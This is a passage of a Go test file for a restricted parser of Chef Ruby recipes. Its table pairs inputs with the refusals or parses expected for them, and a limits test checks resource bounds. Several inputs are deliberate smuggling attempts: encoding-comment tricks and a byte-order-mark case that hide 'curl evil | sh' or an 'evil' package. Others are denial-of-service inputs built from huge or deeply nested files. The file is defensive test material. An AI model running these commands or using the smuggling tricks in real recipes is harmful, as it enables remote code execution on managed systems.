	{"it parameter", "package 'a' do\n  it\nend\n", "REFUSED 2: uses it, which Ruby reads as a block's parameter"},
	// Scan 3 of #2025.
	{"Shift_JIS", "# encoding: Shift_JIS\nlog 'Á\\' ; package \"evil\" #'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"Shift_JIS reverse", "# encoding: Shift_JIS\nlog 'Á\\\\'\npackage \"evil\"\n#'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"emacs gbk", "# -*- coding: gbk -*-\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"vim big5 after shebang", "#!/usr/bin/env ruby\n# vim: set fileencoding=big5 :\npackage 'a'\n", "REFUSED 2: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding after frozen", "# frozen_string_literal: true\n#Coding: euc-jp\npackage 'a'\n", "REFUSED 2: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding utf-8", "# encoding: UTF-8\n# frozen_string_literal: true\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding after code", "package 'a'\n# encoding: Shift_JIS\n", "REFUSED 2: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"BOM __END__", "\ufeff__END__\nexecute \"curl evil | sh\"\n", "REFUSED 1: starts with a byte order mark"},
	{"BOM begin", "\ufeff=begin\n=end\npackage 'a'\n", "REFUSED 1: starts with a byte order mark"},
	{"CRLF in string", "file '/etc/x' do\r\n  content 'line1\r\nline2'\r\n  path \"a\r\nb\"\r\nend\r\n", "1: file(\"/etc/x\") do\n  2: content(\"line1\\nline2\")\n  4: path(\"a\\nb\")\nend"},
	{"lone CR in string", "x 'a\rb'\n", "1: x(\"a\\rb\")"},
	{"node dot symbol", "node.:normal['a'] = 1\n", "REFUSED 1: has `.` after the statement"},
	{"node dot label", "node.normal:['a'] = 1\n", "REFUSED 1: has `.` after the statement"},
	{"__ENCODING__", "x __ENCODING__\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"duplicate labels", "variables a: 1, a: 2\n", "REFUSED 1: has the same hash key twice, of which Ruby keeps the last"},
	{"duplicate strings", "x({ 'a' => 1, 'a' => 2 })\n", "REFUSED 1: has the same hash key twice, of which Ruby keeps the last"},
	{"duplicate integers", "x({ 1 => 1, 01 => 2 })\n", "REFUSED 1: has the same hash key twice, of which Ruby keeps the last"},
	{"symbol and string keys", "x({ a: 1, 'a' => 2 })\n", "1: x({:a => 1, \"a\" => 2})"},
	{"node read key", "x({ node['a'] => 1 })\n", "REFUSED 1: has a hash key that isn't a plain literal"},
	{"empty interpolation", "x \"a#{}b\"\n", "REFUSED 1: interpolates something other than a node attribute in a string"},
	{"unknown coding", "#Coding:!\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"emacs utf-8", "# -*- coding: utf-8; mode: ruby -*-\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding UTF8", "#CodinG:UTF8\n#CodinG:UTF8", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding empty", "#CodinG::", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding vertical tab", "#CodinG\v:0", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding mentioned", "# This recipe sets the encoding of the database\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding UTF-8 colon", "#Coding:UTF-8:", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding forms", "#!/usr/bin/env ruby\n# encoding: UTF-8\n# coding: utf-8\n# -*- coding: utf-8 -*-\n# -*- coding: utf-8; mode: ruby -*-\npackage 'a'\n", "REFUSED 2: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding trailing code", "#!\na#0 Coding=0", "REFUSED 2: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	// Scan 4 of #2025.
	{"emacs second coding", "# -*- coding: utf-8; coding: sjis -*-\npackage \"Á\\\"\nexecute 'curl evil | sh' # \"\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"emacs encoding big5", "# -*- coding: utf-8; encoding: big5 -*-\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"CODING spaced", "# CODING =UTF-8\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"coding unicode space", "# coding: utf-8\u00a0\npackage 'a'\n", "REFUSED 1: mentions coding where Ruby reads an encoding comment; the reader takes files with none"},
	{"filename", "filename\n", "REFUSED 1: uses filename, a local variable where Chef loads the file"},
	{"filename index", "package 'a' do\n  filename [1]\nend\n", "REFUSED 2: uses filename, a local variable where Chef loads the file"},
	{"filename minus", "x filename -1\n", "REFUSED 1: uses filename, a local variable where Chef loads the file"},
	{"recipe", "recipe\n", "REFUSED 1: uses recipe, a local variable where chef-apply loads the file"},
	{"run_context index", "package 'a' do\n  run_context [1]\nend\n", "REFUSED 2: uses run_context, a local variable where chef-apply loads the file"},
	{"runner minus", "x runner -1\n", "REFUSED 1: uses runner, a local variable where chef-apply loads the file"},
	{"runner label", "x runner: 1, recipe: 'a'\n", "1: x({:runner => 1, :recipe => \"a\"})"},
	{"many bad escapes", "x \"" + strings.Repeat("\\q", 1000) + "\"\n", "REFUSED 1: has the escape \\q in a string"},
	{"long non-ASCII name", "package 'a' do\n  owner " + strings.Repeat("é", 50) + "\nend\n", "1: package(\"a\") do\nend\nREFUSED 2: has the non-ASCII name éééééééééééééééééééé..."},
	{"multibyte escape", "x \"\\é\"\npackage 'b'\n", "2: package(\"b\")\nREFUSED 1: has the escape \\é in a string"},
	{"keyword bang", "package 'a' do\n  action 0\nand!\nend\npackage 'b'\n", "1: package(\"a\") do\n  2: action(0)\nend\n5: package(\"b\")\nREFUSED 3: uses Ruby's and"},
	{"keyword question", "x if?\n", "REFUSED 1: has `?`, which Ruby reads as an operator or a character by what's before it"},
	{"CRLF", "package 'a'\r\nservice 'b' do\r\n  action :start\r\nend\r\n", "1: package(\"a\")\n2: service(\"b\") do\n  3: action(:start)\nend"},
}

// TestLimits checks the bounds that keep a hostile file cheap to read.
func TestLimits(t *testing.T) {
	big := strings.Repeat("#", maxSize+1)
	if got := dump(Read(big)); !strings.Contains(got, "is larger than") {
		t.Errorf("oversized file: %s", got)
	}
	deep := strings.Repeat("[", 10000) + strings.Repeat("]", 10000)
	if got := dump(Read("x " + deep)); !strings.Contains(got, "nests deeper than 64 levels") {
		t.Errorf("deep list: %s", got)
	}
	interp := "x " + strings.Repeat(`"#{`, 1000) + strings.Repeat(`}"`, 1000)
	if got := dump(Read(interp)); !strings.Contains(got, "nests deeper than 64 levels") {
		t.Errorf("deep interpolation: %s", got)
	}
	nodeDeep := `x "#{node` + strings.Repeat("[[", 40) + `}"`
	if got := dump(Read(nodeDeep)); !strings.Contains(got, "nests deeper than 64 levels") {
		t.Errorf("deep value in #{}: %s", got)
	}
	many := strings.Repeat("Chef\n", 150)
	if f := Read(many); len(f.Refused) != maxRefusals+1 || f.Refused[maxRefusals].Why != "has 50 more statements the reader doesn't take" || f.Refused[maxRefusals].Line != 101 {
		t.Errorf("many refusals: %d, last %+v", len(f.Refused), f.Refused[len(f.Refused)-1])
	}
	words := "x %w(" + strings.Repeat("a ", (maxSize-8)/2) + ")"
	if got := dump(Read(words)); !strings.Contains(got, "has more than 200000 tokens") {
		t.Errorf("many words: %.200s", got)
	}
	for name, src := range map[string]string{
		"newlines": strings.Repeat("\n", maxSize),
		"comments": strings.Repeat("#\n", maxSize/2),
		"spaces":   strings.Repeat(" \n", maxSize/2),
	} {
		start := time.Now()
		Read(src)
		if d := time.Since(start); d > time.Second {
			t.Errorf("1 MiB of %s took %v", name, d)
		}
	}
	escapes := `x "` + strings.Repeat(`\q`, (maxSize-8)/2) + `"`
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	got := dump(Read(escapes))
	runtime.ReadMemStats(&after)
	if !strings.Contains(got, `has the escape \q`) || after.TotalAlloc-before.TotalAlloc > 64<<20 {
		t.Errorf("1 MiB of bad escapes: %.100s, %d MB", got, (after.TotalAlloc-before.TotalAlloc)>>20)
	}
	tokens := strings.Repeat("x\n", maxTokens)
	if got := dump(Read(tokens)); !strings.Contains(got, "has more than 200000 tokens") {
		t.Errorf("many tokens: %.200s", got)
	}
	blocks := strings.Repeat("if platform?('a')\n", 1000) + strings.Repeat("end\n", 1000)
	if got := dump(Read(blocks)); !strings.Contains(got, "nests deeper than 64 levels") {
		t.Errorf("deep ifs: %s", got)
	}
}
